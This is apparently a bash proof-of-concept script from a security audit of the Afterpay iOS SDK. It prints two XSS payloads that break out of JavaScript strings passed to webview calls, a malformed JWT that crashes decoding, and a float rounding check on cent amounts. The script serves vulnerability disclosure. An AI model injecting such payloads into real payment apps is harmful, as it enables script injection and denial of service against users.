#!/bin/bash

echo "--- Afterpay iOS SDK Security Audit PoC ---"

# 1. XSS Injection in CheckoutV2 (handleToken)
echo -e "\n[1] XSS Payload for CheckoutV2 (handleToken):"
TOKEN_PAYLOAD="'); alert('XSS_SUCCESS_1'); //"
echo "Malicious Token: $TOKEN_PAYLOAD"
echo "Injected JS: bootstrapWebView.evaluateJavaScript(\"openCheckout('{\\\"token\\\":\\\"$TOKEN_PAYLOAD\\\",...}');\")"

# 2. XSS Injection in WidgetView (token)
echo -e "\n[2] XSS Payload for WidgetView (token):"
WIDGET_TOKEN_PAYLOAD="token\", alert('XSS_SUCCESS_2'), \""
echo "Malicious Widget Token: $WIDGET_TOKEN_PAYLOAD"
echo "Injected JS: webView.evaluateJavaScript(\"createAfterpayWidget(\\\"$WIDGET_TOKEN_PAYLOAD\\\", null), ...\")"

# 3. Denial of Service (JWT Crash)
echo -e "\n[3] DoS Payload for JWT.decode (Malformed JWT):"
MALFORMED_JWT="not_a_jwt"
echo "Input: $MALFORMED_JWT"
echo "Result in Swift: jwt.components(separatedBy: \".\")[1] -> CRASH (Index out of range)"

# 4. Financial Rounding Error Simulation
echo -e "\n[4] Financial Rounding Error Simulation (0.29 case):"
cat << 'EOF' > rounding_poc.py
amount = 0.29
cents = int(amount * 100)
print(f"Amount: {amount}")
print(f"Expected Cents: 29")
print(f"Actual Cents (via double/float): {cents}")
if cents != 29:
    print("VULNERABILITY CONFIRMED: Rounding error detected.")
else:
    print("NO VULNERABILITY (in this environment's float implementation)")
EOF
python3 rounding_poc.py
rm rounding_poc.py

echo -e "\n--- End of PoC ---"
